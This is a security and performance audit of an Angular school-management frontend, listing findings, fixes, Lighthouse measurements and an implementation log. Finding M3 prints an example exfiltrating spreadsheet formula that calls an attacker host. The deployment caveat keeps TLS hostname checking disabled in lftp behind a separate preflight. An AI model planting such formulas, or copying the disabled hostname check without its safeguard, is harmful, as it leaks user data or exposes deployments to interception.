# AlOtrojah frontend — security & performance audit (2026-11-29)

Read-only audit of `alotrojah_Frontend` (Angular 22, zoneless, standalone
components, signals). This audit made no application-code changes; the working
tree already contains two uncommitted user-role UI edits from the earlier
backend-hardening pass (noted at the end). The backend was already audited and
its fixes are deployed (live API check: explicit-origin CORS, security headers,
generic 404s).

**Method:** full source review, production header checks, `npm audit`,
production + debug builds, esbuild bundle stats, Lighthouse 13 on the live
production login route, and a local Lighthouse run with the proposed CSP
headers. A security-reviewer and a TypeScript/auth-logic specialist
independently reviewed the same tree; their findings are included.

**Bottom line:** no Critical findings. **Five High-impact items:** FTPS
deployment without TLS certificate verification; an auth refresh race that can
overwrite a newer login/logout; a retried-request error path that logs the user
out after a successful refresh; `resource().value()` throwing in error states
and freezing several pages; and a delegation redeem flow that cannot work for
its intended WhatsApp recipient. Three Medium security items (missing
CSP/anti-framing headers, missing HSTS on the apex, CSV formula injection) plus
medium lifecycle/reliability defects. Runtime performance is already
excellent: production Lighthouse **100 performance / 100 accessibility / 100
best-practices / 91 SEO**, LCP 0.9 s, TBT 70 ms, CLS 0, 378.8 kB total transfer.

## Security findings

| ID | Severity | Finding |
|---|---|---|
| H1 | High | FTPS deployment disables TLS certificate verification |
| M1 | Medium | No CSP / anti-framing / security headers on the SPA origin |
| M2 | Medium | No HSTS on the apex domain |
| M3 | Medium | CSV formula injection in the groups export |
| L1 | Low | GET cache key/lifetime issues (unbounded, collisions, `/auth/me` cached) |
| L2 | Low | Sanitized HTML injection via group names in calendar titles |
| L3 | Low | JWT in JS-readable sessionStorage under a bundled key |
| L4 | Low | Delegation token carried in the URL query string |
| L5 | Low | Auth interceptor attaches the JWT to every HttpClient URL |
| L6 | Low | Deploy trigger accepts a static token via GET; extractor can stay resident |
| L7 | Low | GitHub Actions are tag-pinned, no explicit permissions |
| L8 | Low | Source maps can be packaged if a debug build is in `dist` |
| L9 | Low | Intended immutable cache rule doesn't match Angular filenames |
| L10 | Low | Third-party Google Fonts (privacy/performance) |

### H1. FTPS deployment disables TLS certificate verification

`.github/workflows/deploy-frontend.yml:111-121` forces FTPS but sets
`ssl:verify-certificate no`. The same pattern exists in the backend workflow
(`.github/workflows/deploy-backend.yml`). FTP credentials go to `~/.netrc` and
are used to upload `frontend.zip` and the token-stamped `deploy.php`.

**Impact:** a network attacker between the GitHub runner and the host can
present any certificate, steal FTP credentials, and/or replace the bundle that
`deploy.php` extracts into `public_html`. A malicious bundle can steal every
user's JWT (tokens are JS-readable), including admins. This is a production
code-integrity issue, not just credential hygiene.

**Fix:** remove `set ssl:verify-certificate no` (require CA + hostname
verification), prefer SFTP with pinned host keys, add an artifact checksum
verified server-side, and rotate FTP/deploy credentials if the workflow has
run over untrusted networks. Apply the same fix to the backend workflow.

### M1. No CSP / anti-framing / security headers on the SPA origin

`src/index.html` contains an inline pre-boot theme script and Google Fonts;
`public/.htaccess` only sets cache headers. Live `https://alotrojah.ma/`
returns no `Content-Security-Policy`, `X-Frame-Options`, `frame-ancestors`,
`X-Content-Type-Options`, `Referrer-Policy`, or `Permissions-Policy`. The API
origin already sends these, highlighting the gap.

**Impact:** defense-in-depth failure. No app-level script sink was found, but
any future DOM-XSS/dependency compromise/inline injection can read the
sessionStorage JWT with no browser restriction; the login/admin UI can be
framed (UI redressing).

**Fix (tested locally — no CSP console violations):**

```apache
Header always set Content-Security-Policy "default-src 'self'; script-src 'self' 'sha256-RYg96OKT5oX8F4PnlM0OMEIji7y/57Nn6nIkwJ5fpOo=' 'sha256-LMY6wYoFV9I4wWzxaq1N/dTpl4iurQktw706UCHK3vM='; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob: https://api.alotrojah.ma; connect-src 'self' https://api.alotrojah.ma; object-src 'none'; base-uri 'self'; frame-src 'none'; frame-ancestors 'none'; form-action 'self'; upgrade-insecure-requests"
Header always set X-Frame-Options "DENY"
Header always set X-Content-Type-Options "nosniff"
Header always set Referrer-Policy "no-referrer"
Header always set Permissions-Policy "camera=(), microphone=(), geolocation=()"
Header always set Cross-Origin-Opener-Policy "same-origin"
Header always set Cross-Origin-Resource-Policy "same-origin"
```

The two `script-src` hashes cover the inline theme guard and Angular's
critical-CSS media-swap script in the built `index.html`. They are identical in
the current production build and local production build. If the inline scripts
change, the hashes must be regenerated (add a CI check). `style-src
'unsafe-inline'` is required for Angular runtime style bindings/inline critical
CSS; a stricter alternative is hashing the two `<style>` blocks and using
`style-src-attr 'unsafe-inline'`, but it is more brittle. Lighthouse's
`csp-xss` advisory suggests adding `'unsafe-inline'` to `script-src` for
ancient browsers; **do not** — it weakens the policy, and Angular 22 targets
modern browsers.

### M2. No HSTS on the apex domain

Live `https://alotrojah.ma/` has no `Strict-Transport-Security`; HTTP does 301
to HTTPS but the first plaintext request is unprotected. The API host sends
HSTS, but HSTS is host-scoped and does not cover `alotrojah.ma`.

**Fix:** add `Header always set Strict-Transport-Security "max-age=31536000;
includeSubDomains"` to the frontend `.htaccess` (add `preload` only when every
subdomain is HTTPS-only).

### M3. CSV formula injection in the groups export

`src/app/features/groups/groups-list.page.ts:43-46` quotes only on `"`, comma,
or newline; it never neutralizes cells starting with `=`, `+`, `-`, `@`, tab,
or CR. The export includes group and teacher names
(`groups-list.page.ts:299-331`), and teachers can rename their own group
(`group-detail.page.ts:89,156-162`) or self-register their name.

**Impact:** a malicious teacher can put `=WEBSERVICE("https://attacker/?"&A1)`
or a DDE formula in a group name; staff opening `groups.csv` in
Excel/LibreOffice may execute it or leak sheet data.

**Fix:** prefix formula-leading cells with `'` (or force text formatting) and
quote every field, e.g.:

```ts
function csvCell(v: string | number): string {
  let s = String(v);
  if (/^[=+\-@\t\r]/.test(s)) s = "'" + s;
  return `"${s.replace(/"/g, '""')}"`;
}
```

XLSX with explicitly text-typed cells is the more robust long-term option.

### Low-risk findings

- **L1 — cache key/lifetime.** `ApiClient` keys GETs on path+params
  (`core/api/api-client.ts:48-93`). Login is a POST, whose `finalize` clears the
  cache, and logout calls `clearLocal()`; no cross-user cache replay was found.
  Remaining issues: the Map is never swept (unique search/pagination keys keep
  `shareReplay` buffers for the tab lifetime), `cacheKey` can collide
  (`{a:'1&b=2'}` vs `{a:'1',b:'2'}`), and `/auth/me` is cached for 30 s. Fix:
  build keys with `URLSearchParams`, sweep/LRU-bound the cache, and bypass the
  cache for auth/identity endpoints.
- **L2 — calendar title HTML.** Group names are joined into the event title
  (`features/planning/seasons-calendar.helpers.ts:254-256`); angular-calendar
  renders titles with `[innerHTML]`
  (`node_modules/angular-calendar/fesm2022/angular-calendar.mjs:448,470`).
  Angular's sanitizer strips scripts/handlers, but a teacher can inject safe
  HTML (`<a>`, `<img>`) into an admin's calendar for phishing/tracking. Escape
  group labels or use a custom event-title template with interpolation.
- **L3 — token storage.** JWT in AES-encrypted sessionStorage with a bundled
  passphrase (`core/storage/*`). The crypto is sound (random salt/IV,
  PBKDF2-SHA256, HMAC-SHA256), but it is obfuscation only; XSS can decrypt it.
  Keep short TTLs and add CSP; HttpOnly cookies if the risk is not accepted.
- **L4 — delegation token in URL query.** `delegate/redeem.page.ts:8,31-39`
  reads `?token=`; the link is shared via WhatsApp. The token lands in history,
  logs, and potentially `Referer`. Prefer a URL fragment (`#token=`) and
  `Referrer-Policy: no-referrer`; keep it short-lived/single-use.
- **L5 — token attached to all HttpClient requests.**
  `core/auth/auth.interceptor.ts:11-18` attaches both auth headers to every
  non-login request, including `/assets/i18n/*.json`. Same-origin today, but a
  future absolute-URL request would leak the JWT. Scope attachment to
  `environment.apiUrl`'s origin; keep the dual `Authorization` +
  `X-Auth-Token` headers (project rule SEC-B02).
- **L6 — deploy extractor.**
  `deploy_script/deploy.php:21` still accepts `?token=` as well as
  `X-Deploy-Token`, and it self-deletes only on success (`:161-164`). Accept
  the header only; delete the extractor on every exit or make the token
  one-time HMAC/timestamped. Backend deploy.php already dropped the GET
  fallback but has the same failure-residency behavior.
- **L7 — Actions supply chain.** Workflows use tag-pinned actions
  (`actions/*@vN`, `shivammathur/setup-php@v2`) with no `permissions:` block.
  Pin full commit SHAs, set `permissions: contents: read`, and review/pin
  `lftp`.
- **L8 — debug build packaging.** `angular.json:65-74` enables source maps for
  `production-debug`; `deploy_script/Build-Zip.php:33-48` packages whatever is
  in `dist/alotrojah/browser`. A manual deploy after a debug build would
  publish TypeScript sources. Production dist and `frontend.zip` are currently
  clean (0 maps, no local API refs). Exclude `*.map` in `Build-Zip.php` and
  fail packaging if maps or `127.0.0.1`/`localhost` URLs are present.
- **L9 — bundle cache rule.** `public/.htaccess:19-21` expects
  `name.hash.js`; Angular emits `name-HASH.js`, so production JS has **no**
  `Cache-Control` and CSS gets a host-default 7 days. Lighthouse estimates
  155 KiB of repeat-visit savings. Fix:
  `<FilesMatch "\.(js|css)$"> Header set Cache-Control "public,
  max-age=31536000, immutable" </FilesMatch>`.
- **L10 — Google Fonts.** `index.html:27-32` loads Amiri/Readex Pro from Google
  (CSS + woff2). That discloses user IP/UA and creates a third-party
  dependency; the fonts are 179 kB of the 379 kB production transfer.
  Self-host subsetted woff2 under `assets/`.

### Informational

- The storage passphrase in `src/app/core/storage/storage-secret.ts:15` is
  intentionally bundled obfuscation, not a credential. Do not rely on it
  against XSS.
- `ng-cryptostore` is vendored (`file:vendor/ng-cryptostore`), so there is no
  registry integrity/provenance; the shipped code uses AES-256-CBC + random
  salt/IV + PBKDF2-SHA256 (default 1000 iterations) + HMAC-SHA256, with no
  network/eval. The key is bundled, so iterations do not create a real
  security boundary.
- `npm audit --omit=dev`: **0 vulnerabilities**. Full audit: 1 high
  (`js-yaml` via `@hey-api/openapi-ts`) + 10 moderate
  (`minimatch`/typescript-eslint chain). These are dev/build tools, not shipped;
  update them to clear advisories.
- `password123`/`admin@example.org` in e2e scripts are local fixtures, not
  production secrets.

## Application logic & reliability (TypeScript specialist)

Read-only second review; `tsc --noEmit` and ESLint are clean. It found no XSS
sinks/open redirects but four high-impact logic defects and several lifecycle
gaps.

| ID | Severity | Finding |
|---|---|---|
| A1 | High | In-flight refresh can overwrite a newer login/logout |
| A2 | High | A failed retried request is treated as a refresh failure and logs out |
| A3 | High | `resource().value()` throws in error state, freezing pages |
| A4 | High (functional) | Delegation redeem link cannot work for an unauthenticated WhatsApp recipient |
| A5 | Medium | UI invites unauthorized target edits (supervisor→admin, student→peer) |
| A6 | Medium | Appearance upload/save latches `busy`/`saving` forever on HTTP error |
| A7 | Medium | Logout clears the session before the dirty-form guard can cancel navigation |
| A8 | Medium | Appearance GET can overwrite a newer upload/save response |
| A9 | Medium | Boot probe clears the token on any error and `ready` has no timeout |
| A10 | Medium | Workspace/Settings lack dirty guards; in-page workspace switches discard drafts |
| A11 | Medium | CSV formula injection (same as security M3) |

### A1. Refresh race can overwrite a newer login or resurrect a logout

`core/auth/auth.service.ts:88-110`: `refreshOnce()` writes `access_token` and
`user` from the refresh response unconditionally, and
`shareReplay({refCount:false})` keeps the request alive. If the user logs in as
B while a refresh for A is in flight, the slower refresh can overwrite B's
token/user; a logout during a refresh can be undone. Fix: capture the token (or
a session epoch incremented by login/logout) at refresh start and drop the
response if it changed; clear/abort `inflightRefresh` in `clearLocal()`; add a
deferred-refresh regression test.

### A2. Retried-request failure is misclassified as refresh failure

`core/auth/auth.interceptor.ts:29-35`: `catchError` wraps both
`refreshOnce()` **and** the retried request. A successful refresh followed by a
500/403/422 on the retry calls `clearLocal()` and redirects to login, discarding
a valid session. Attach the logout `catchError` only to the refresh source,
then `switchMap` the retry.

### A3. `resource().value()` throws in error state and freezes pages

Angular's resource `value()` throws when the resource is in `error` state, so
`?? []`/`?? null` does not help. Pages that render `.value()` without first
checking `error()`/`hasValue()` freeze on any 4xx/5xx. Confirmed in news,
student detail, workspace, redeem, user detail, notifications, lists, centers,
levels, exam detail, and dashboard. The repo already encodes two of these as
known broken-behaviour e2e detectors (isolation crawl, comms flow). Fix:
`@if (x.error()) { error state } @else if (x.hasValue()) { x.value() }`, and in
dependent params use `parent.hasValue() ? parent.value() : null`; sweep every
`.value()` read in templates/computeds/effects.

### A4. Delegation redeem flow is unreachable for guests

`delegate/redeem` is documented public but is a child of the authenticated
shell; `roleGuard` redirects guests to `/login` without a `returnUrl`, and login
always navigates to `/`. With per-tab sessionStorage, even a logged-in teacher
opening the WhatsApp link in a new tab has no session, so the token query is
lost. Fix: make redeem truly token-authenticated at a top-level public route
(backend contract permitting) or preserve/validate an internal `returnUrl`
through login; add the proper roles to the route.

### A5–A11 (medium lifecycle)

- **A5 — UI-only authorization.** Supervisors can open `/users/{adminId}` and
  students `/students/{otherId}`; the edit form is shown and submits privileged
  fields. The backend now rejects these requests, but the UI should compute an
  explicit `canManageTarget` and hide/disable the form; do not send
  `role`/`center_id`/`password`/`is_active` unless allowed and changed.
- **A6 — busy latch.** Settings upload/save subscriptions use `next`/`complete`
  but no `error`; after a 422/500, `busy`/`saving` stay set and controls remain
  disabled until reload. Use `finalize` or an `error` handler.
- **A7 — logout vs dirty guard.** `logout()` clears local state synchronously
  then navigates; if the dirty-form guard cancels the navigation, the page
  remains editable but the session is gone. Confirm/complete navigation first.
- **A8 — appearance race.** `load()` is sequence-guarded but upload/save/remove
  responses are not; an older `GET /appearance` can apply after a mutation and
  revert the preview. Bump the sequence for mutation responses.
- **A9 — boot probe.** `init()` clears the token on any `/auth/me` error
  (including 5xx/offline) and `ready` has no timeout; a stalled probe blocks all
  guarded navigation. Clear only on 401/403; add a bounded timeout/retry.
- **A10 — dirty guards.** `/entry` and `/settings` have no `canDeactivate`
  guard; workspace group/week/session switches discard drafts silently. Add the
  shared `leaveController()`/`dirtyGuard`, confirm in-page switches, and
  disable editing while saving.
- **A11 — CSV injection** (see M3).

**Low items from this review:** route-data casts fail open if `roles` is
missing; `SecureStorageService` returns raw strings on decrypt failure and
storage calls can throw outside its try; response envelopes ignore `success`;
password validators (edit-mode `clearValidators`, login minLength 8 blocking
legacy passwords, no 72-byte bcrypt cap on register); module-level
`dialogOpen` can latch if the dialog fails; student exam/timeline pages rely
only on server ownership checks; client upload MIME/size checks are UX-only;
appearance CSS URLs are interpolated without `new URL()` validation; the
appearance singleton is not reset on user change; clipboard write rejections
are unhandled.

**Checked clean by this review:** no app XSS sinks, error dialogs use an
allowlist of backend codes rather than raw messages, refresh is not retried
into a loop, admin-only routes carry roles, typed reactive forms, strict
TypeScript/ESLint, and no cross-account cache replay through the UI (login is a
POST and clears the GET cache).

## Performance findings

### Measurements

- **Production build:** initial **537.51 kB raw / 140.45 kB estimated
  transfer**; warning budget 520 kB (over by 17.51 kB). Lazy chunks: Chart.js
  page 194.48 kB, calendar page 147.91 kB, etc. Total dist 1.87 MB / 98 files.
- **Lighthouse (production, mobile):** Performance **100**, Accessibility
  **100**, Best Practices **100**, SEO **91**. FCP/LCP **0.9 s**, TBT **70 ms**,
  CLS **0**, Speed Index 2.1 s, TTI 2.8 s; **378.8 kB** over 21 requests.
- **Lighthouse (local production build with proposed CSP):** no console
  errors; CSP hashes validated; performance 99 (uncompressed local server —
  not authoritative; project docs note dev-server numbers are meaningless).
- Production transfer breakdown: fonts **179.1 kB** (Amiri 106.2+19.2, Readex
  Pro 31.2+22.5), JS ~151 kB br, i18n ar+en 23 kB br, CSS 12.6 kB br.
- `npm audit` including dev: 11 advisories (1 high/10 moderate); production 0.

### Opportunities, in impact order

1. **Lazy-load the CDK dialog used by the global error interceptor.** The
   interceptor statically imports `AppDialogService`
   (`core/api/error.interceptor.ts:4,24`), pulling CDK overlay/dialog/portal/
   focus/a11y into the initial bundle (~82.7 kB raw, ~25 kB transfer). A dynamic
   import in the error path moves it to a lazy chunk and brings the initial
   bundle to roughly 455 kB raw — under budget. The dialog still appears on the
   first API error after a one-time chunk fetch.
2. **Fix immutable caching for hashed JS/CSS (L9).** Removes ~155 KiB of
   repeat-visit transfers; also aligns CSS with the intended 1-year policy.
3. **Self-host/subset fonts.** Fonts are 47% of transfer and the largest
   third-party dependency. Self-hosting enables a stricter CSP, removes the
   Google connection chain, and allows glyph subsetting/preload.
4. **Stop loading the English fallback on boot.** `provideTranslateService` sets
   `fallbackLang: 'en'` and the network trace shows both `ar.json` and
   `en.json` fetched on the login route. Serving only the active language (or
   loading the fallback on demand) saves a request and ~10.7 kB br.
5. **Move `angular-calendar.css` (11.7 kB) and `flatpickr.css` (15.4 kB) out of
   global styles.** They are only needed by lazy features. Moving them into the
   owning lazy components removes ~27 kB from the initial CSS; test that the
   shared date-picker doesn't duplicate the flatpickr CSS across chunks.
6. **Chart.js is already hand-registered/tree-shaken**
   (`shared/ui/chart/chart.component.ts:33-46`); its 194 kB chunk is lazy and
   only loaded for chart pages. No action unless dashboard load becomes a
   concern.
7. **`ng-cryptostore` costs ~34.6 kB raw / ~11 kB transfer in the initial
   bundle** for storage obfuscation. If the threat model accepts plaintext
   sessionStorage (tab-scoped), removing it further reduces initial JS; if kept,
   do it as an explicit product decision.
8. **Component style budgets:** `scoring.page.scss` 17.96 kB and
   `term-results.page.scss` 17.36 kB exceed the 16 kB warning (under the 18 kB
   error). Not critical; trim or raise the warning.
9. **Cache hygiene:** use `URLSearchParams` for keys, sweep/LRU-bound
   `ApiClient` entries, and bypass `/auth/*` identity endpoints (L1), so long
   sessions with many filter/pagination combinations don't retain stale
   response observables. Login already clears the cache via the POST
   `finalize`.

### Already good

- Zoneless Angular 22 + OnPush/signals; route-level lazy loading; hashed bundle
  names; Brotli compression; critical CSS inlined (14.8 kB); no third-party JS;
  no console errors; no source maps in production; no localhost API URLs in
  production; `npm audit --omit=dev` clean.
- Production Lighthouse 100 performance with 0.9 s LCP, 70 ms TBT and 0 CLS.
- Accessibility 100 (Lighthouse); no third-party scripts; all external links
  use `rel="noopener"`.

## Remediation plan

**Phase 0 — session correctness and page reliability (highest user impact)**

1. Fix the refresh race and the retried-request logout path (A1/A2), with
   deferred-refresh and retry-500 regression tests.
2. Sweep every `resource().value()` read to gate on `error()`/`hasValue()`
   (A3) — news, student detail, workspace, redeem, user detail, lists,
   dashboard, centers, levels, exam detail.
3. Make delegation redeem reachable for the WhatsApp recipient (public
   token-auth route, or a validated internal `returnUrl` through login) (A4).
4. Hide/disable edit forms and privileged fields when the actor may not manage
   the target (A5).
5. Form lifecycle: `finalize` busy/saving (A6), logout before dirty-guard
   confirmation (A7), appearance mutation sequencing (A8), boot-probe
   error/timeout handling (A9), dirty guards on workspace/settings and
   in-page switches (A10).

**Phase 1 — low-risk, high-value (no framework changes)**

6. Frontend `.htaccess`: security headers/CSP (tested hashes), HSTS, and the
   cache rule fix (M1, M2, L9).
7. Add `public/robots.txt` (a real file; the SPA fallback currently serves
   `index.html` for `/robots.txt`, 34 parser errors, SEO 91). Decide whether to
   disallow the private app entirely or allow `/login`/`/register`.
8. CSV neutralization (M3/A11).
9. Cache key construction with `URLSearchParams`, LRU/TTL sweep, bypass
   `/auth/*` identity endpoints (L1).
10. Frontend `deploy.php`: header-only token; delete extractor on all exits
    (L6).
11. `Build-Zip.php`: reject/exclude `.map`; fail on localhost API URLs (L8).
12. Actions: pin SHAs, `permissions: contents: read` (L7).
13. Update dev dependencies (audit advisories).

**Phase 2 — performance and defense-in-depth**

14. Lazy-load `AppDialogService` in the error interceptor; re-measure initial
    bundle.
15. Self-host/subset fonts; remove preconnect/Google Fonts (L10).
16. Load only the active locale at boot; lazy-load fallbacks.
17. Move calendar/flatpickr CSS into lazy consumers.
18. Scope auth headers to the API origin (L5) — respect the SEC-B02 dual-header
    rule.
19. Delegation token in fragment + `Referrer-Policy: no-referrer` (L4).
20. Calendar title escaping/custom template (L2).

**Deployment security (before the next deploy)**

21. Enable FTPS certificate verification (H1), test the host certificate, and
    rotate FTP/deploy credentials if the workflow has ever run over an
    untrusted network. Prefer SFTP.
22. Add a CSP hash check to CI so a future Angular build cannot silently change
    the inline scripts and break/loosen the policy.

## Verification evidence

- `https://alotrojah.ma/` headers: no CSP/HSTS/XFO/nosniff/referrer/permissions;
  `Cache-Control: no-cache` on index; CSS `max-age=604800`; JS no
  `Cache-Control`; Brotli enabled; HTTP→HTTPS 301.
- `.map` requests return the SPA `index.html` (200, `text/html`), not source
  maps; production bundle contains `api.alotrojah.ma`, no localhost URLs.
- `npm audit --omit=dev`: 0; full audit: 11 dev advisories.
- Production Lighthouse 13 (mobile) and local production-build Lighthouse with
  the proposed CSP: scores above; `errors-in-console` empty under CSP.
- `npm run format:check`, `npm run typecheck`, `npm run build`, `npm test` all
  pass (47 files / 294 tests); ESLint clean. E2E was not run.
- TypeScript/auth specialist (read-only): `tsc --noEmit` and ESLint pass; no
  application XSS sinks or open redirects; A1–A11 above.
- Current `dist/alotrojah/browser` is a clean production build: 0 `.map` files,
  0 local API references.

## Notes / accepted items

- No application `innerHTML`, `bypassSecurityTrust*`, `DomSanitizer`, `eval`,
  `new Function`, `document.write`, iframes, or dynamic script injection was
  found. No current `returnUrl`/open redirect was found; if one is added for A4,
  validate it as internal-only. No credentials in URLs/logs. Login and register
  use HTTPS POST bodies.
- Route guards are UX-only; backend authorization is authoritative (backend
  audit completed separately).
- `/delegate/redeem` is nested under the authenticated shell (`app.routes.ts`),
  so an unauthenticated guest following the WhatsApp link is redirected to
  login and the token is not redeemed; the flow fails closed. Consider making
  the redeem route public-but-authenticated-API, or preserving the token
  through login.
- The frontend production build is currently the 2026-11-08 bundle; the local
  user-role UI change and these recommendations are not deployed. The backend
  fixes are already deployed (HEAD `8631cbe`).

## Implementation status (2026-11-29, uncommitted)

**Applied:** auth refresh/session races (A1/A2) including a `SessionChangedError`
that cannot log out a newer session, the boot-probe 401/403-only clear plus a
10 s timeout (A9), navigation-first logout so dirty guards can cancel it (A7),
validated internal `returnUrl` through login and the teacher-only redeem route
(A4), redeem error rendering (part of A3), settings busy/saving error resets
(A6), appearance load-sequence guards (A8), CSV formula neutralization (M3),
encoded/LRU/`/auth/*`-bypassing GET cache (L1), lazy CDK error dialog (14),
CSP/HSTS/nosniff/frame/referrer/permissions/COOP/CORP headers with the two
verified SHA-256 inline-script hashes, corrected immutable cache regex, and
`robots.txt` (M1/M2/L9), header-only self-deleting frontend extractor (L6),
`Build-Zip.php` source/local-API rejection (L8), and `contents: read` +
FTPS certificate verification + production header assertions in both
workflows (L7/H1).

**Verification:** `npm run format:check`, `npm run typecheck`, `npm run build`
(initial total 464.37 kB raw / 123.65 kB transfer, down from 537.5/140.4;
only the pre-existing style-budget and NG8102 warnings), and `npm test`
(47 files / **295 tests**) pass. The two CSP hashes were recomputed from the
fresh build and match the values in `.htaccess`. `npm run e2e` was attempted:
it fails before any spec because `playwright.config.ts` still launches
`php artisan serve` on `:8000` (`Could not open input file: artisan`), while
the current native backend and frontend environment use `:8001`; this is a
pre-existing harness defect, not a regression from these changes.

**Second full-stack pass (2026-11-29, uncommitted):** the remaining
render-path `resource().value()` throws were swept across dashboard, detail,
plans, levels, exams, groups, students/users, reports, centers, news,
notifications and scoring; plans no longer copy the previous term into a newly
selected term; workspace and exam-composer unsaved work is guarded; 401 expiry
preserves dirty-page sessions; group/season edit failures show an error state;
centers and pupil-group pickers walk all pages; destructive news/notification
deletes confirm; student `left` and cancel-dirty behavior are fixed. The
accessibility pass added focus traps to the setup guide/mobile drawer/users and
scoring dialogs, dropdown keyboard navigation and focus return, pupil-specific
score names, Enter-bubbling fixes, visible input focus, contrast/token repairs,
translated labels and removal of the inert sidebar search. Backend fixes are
recorded in the backend `docs/Agent.md` (cross-center group update, centerless
staff fail-closed, Murajaa module match, camelCase resource params, student
score self-filter, exam average/type validation, center-scoped `/dashboard/me`,
board overview, account-wide rate limit). Verification: frontend gates pass
with **295/295** tests; backend PHP lint, migrations on `alotrojah_verify`,
session generator **PASS**, and a 13-endpoint API smoke all pass. E2e remains
blocked by the stale Playwright config/port setup.

**Not applied:** a few remaining page-level `.value()` paths (season calendar
and a couple of secondary pickers/panels), UI target-authorization affordances
(A5), some in-page dirty switches outside the workspace/exam/group flows,
font subsetting/self-hosting, loading only the active locale, moving
calendar/flatpickr CSS, delegation-token fragment work, and dev-dependency
advisories.

**Deployment caveat:** FTPS verification is enabled, but the certificate served
on `alotrojah.ma:21` is valid only for `serveur137.heberjahiz.com` (no
`alotrojah.ma` SAN). The workflows connect to `FTP_HOST` so the FTP account root
stays correct, run an OpenSSL preflight that verifies the certificate chain and
hostname against `FTP_TLS_HOST` (default `serveur137.heberjahiz.com`; repository
variable override), and use lftp `ssl:check-hostname no` with
`ssl:verify-certificate yes` for the connection itself. The new `.htaccess`
headers cannot be verified until deployed; the workflow asserts
CSP/HSTS/nosniff/XFO after upload.
